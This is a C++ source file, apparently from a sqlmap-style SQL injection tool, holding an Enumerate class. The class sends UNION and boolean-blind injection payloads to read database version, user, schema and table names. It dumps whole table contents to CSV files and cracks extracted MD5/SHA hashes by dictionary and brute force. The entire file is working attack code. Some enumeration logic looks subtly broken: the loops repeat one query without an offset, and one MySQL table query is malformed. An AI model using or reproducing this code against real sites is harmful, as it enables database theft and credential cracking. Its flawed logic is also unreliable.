#include "Enumerate.h"
#include "HttpRequest.h"
#include "Utils.h"
#include "InjectCore.h"
#include "Detection.h"
#include "DataSave.h"
#include "Log.h"
#include "CryptoUtil.h"
#include "DictCrack.h"
#include "BruteCharCrack.h"
#include "ParamDetect.h"

std::string Enumerate::FetchDbVersion(const SqlmapConfig& cfg)
{
    SqlmapConfig tempCfg = cfg;
    tempCfg.postData = "' UNION SELECT VERSION(),NULL-- -";
    return HttpRequest::SendRequest(tempCfg);
}

std::string Enumerate::FetchCurrentUser(const SqlmapConfig& cfg)
{
    SqlmapConfig tempCfg = cfg;
    tempCfg.postData = "' UNION SELECT USER(),NULL-- -";
    return HttpRequest::SendRequest(tempCfg);
}

std::string Enumerate::FetchCurrentDatabase(const SqlmapConfig& cfg)
{
    SqlmapConfig tempCfg = cfg;
    tempCfg.postData = "' UNION SELECT DATABASE(),NULL-- -";
    return HttpRequest::SendRequest(tempCfg);
}

std::vector<std::string> Enumerate::EnumAllDatabase(const SqlmapConfig& cfg, DBType dbType)
{
    std::vector<std::string> dbList;
    if (dbType != DB_MYSQL) return dbList;
    std::string sql = "SELECT SCHEMA_NAME FROM INFORMATION_SCHEMA.SCHEMATA";
    for (int i = 1;i <= 20;i++)
    {
        std::string data = BinaryBlindFetchData(sql, cfg, dbType, cfg.injectCloseChar);
        if (data.empty()) break;
        dbList.push_back(data);
    }
    return dbList;
}

std::vector<std::string> Enumerate::EnumTableByDb(const std::string& dbName, const SqlmapConfig& cfg, DBType dbType)
{
    std::vector<std::string> tableList;
    if (dbType != DB_MYSQL) return tableList;
    std::string sql = "SELECT TABLE_NAME FROM " + dbName + ".INFORMATION_SCHEMA.TABLES";
    for (int i = 1;i <= 30;i++)
    {
        std::string data = BinaryBlindFetchData(sql, cfg, dbType, cfg.injectCloseChar);
        if (data.empty()) break;
        tableList.push_back(data);
    }
    return tableList;
}

std::string Enumerate::BinaryBlindFetchData(const std::string& sql, const SqlmapConfig& cfg, DBType dbType, const std::string& closeChar)
{
    std::string result;
    const int charMin = 32;
    const int charMax = 126;
    for (int pos = 1; pos <= 100; pos++)
    {
        int left = charMin;
        int right = charMax;
        int targetChar = 0;
        bool findEnd = false;
        while (left <= right)
        {
            int mid = (left + right) / 2;
            std::string pay = InjectCore::GenBinaryBoolPayload(sql, pos, (unsigned char)mid, true, dbType, closeChar);
            SqlmapConfig tempCfg = cfg;
            if (!tempCfg.postData.empty())
                tempCfg.postData = ParamDetect::ReplaceParamPayload(tempCfg.postData, tempCfg.detectParams[0], pay);
            else
                tempCfg.url = ParamDetect::ReplaceParamPayload(tempCfg.url, tempCfg.detectParams[0], pay);
            std::string resp = HttpRequest::SendRequest(tempCfg);
            std::string originResp = HttpRequest::SendRequest(cfg);
            if (Detection::CheckInjectVuln(originResp, resp, cfg))
                left = mid + 1;
            else
                right = mid - 1;
        }
        targetChar = left;
        if (targetChar < charMin || targetChar > charMax) break;
        result += (char)targetChar;
    }
    return result;
}

std::vector<std::string> Enumerate::ParseEncryptRow(const std::vector<std::string>& rowData, SqlmapConfig& cfg)
{
    std::vector<std::string> resRow;
    for (auto& field : rowData)
    {
        std::string workStr = field;
        if (cfg.autoDecodeEncData)
            workStr = CryptoUtil::AutoDecode(workStr);
        if (cfg.enableHashDictCrack)
        {
            std::string plain = DictCrack::AutoCrackHash(field, cfg.dictContent);
            if (!plain.empty()) workStr += " | [字典明文]:" + plain;
        }
        if (cfg.enableAsciiBrute)
        {
            std::string bruteRes = BruteCharCrack::AutoBruteHash(field, cfg.bruteMaxCharLen, cfg.bruteRunTimeout);
            if (!bruteRes.empty()) workStr += " | [穷举明文]:" + bruteRes;
            else if (CryptoUtil::IsMd5Hash(field) || CryptoUtil::IsSha1Hash(field) || CryptoUtil::IsSha256Hash(field))
                workStr += " | [穷举无结果]";
        }
        resRow.push_back(workStr);
    }
    return resRow;
}

std::vector<std::vector<std::string>> Enumerate::DumpTableContent(const std::string& db, const std::string& table, SqlmapConfig& cfg, DBType dbType)
{
    std::vector<std::vector<std::string>> rawData;
    std::vector<std::vector<std::string>> decodeData;
    int start = cfg.dumpStartIndex;
    int stop = cfg.dumpStopIndex;
    if (stop <= start) stop = start + 20;
    for (int i = start; i <= stop; i++)
    {
        std::string sql = "SELECT * FROM " + db + "." + table + " LIMIT " + std::to_string(i) + ",1";
        std::string rawStr = BinaryBlindFetchData(sql, cfg, dbType, cfg.injectCloseChar);
        auto splitRow = Utils::SplitStr(rawStr, ',');
        if (splitRow.empty()) continue;
        rawData.push_back(splitRow);
        auto parseRow = ParseEncryptRow(splitRow, cfg);
        decodeData.push_back(parseRow);
    }
    DataSave::ExportToCsv("raw_dump_" + db + "_" + table + ".csv", rawData);
    DataSave::ExportToCsv("decrypt_dump_" + db + "_" + table + ".csv", decodeData);
    Log::PrintConsole(LOG_INFO, "数据表原始数据与解析数据已导出CSV");
    return decodeData;
}

int Enumerate::CountTableRows(const std::string& db, const std::string& table, const SqlmapConfig& cfg)
{
    std::string sql = "SELECT COUNT(*) FROM " + db + "." + table;
    std::string countStr = BinaryBlindFetchData(sql, cfg, DB_MYSQL, cfg.injectCloseChar);
    return atoi(countStr.c_str());
}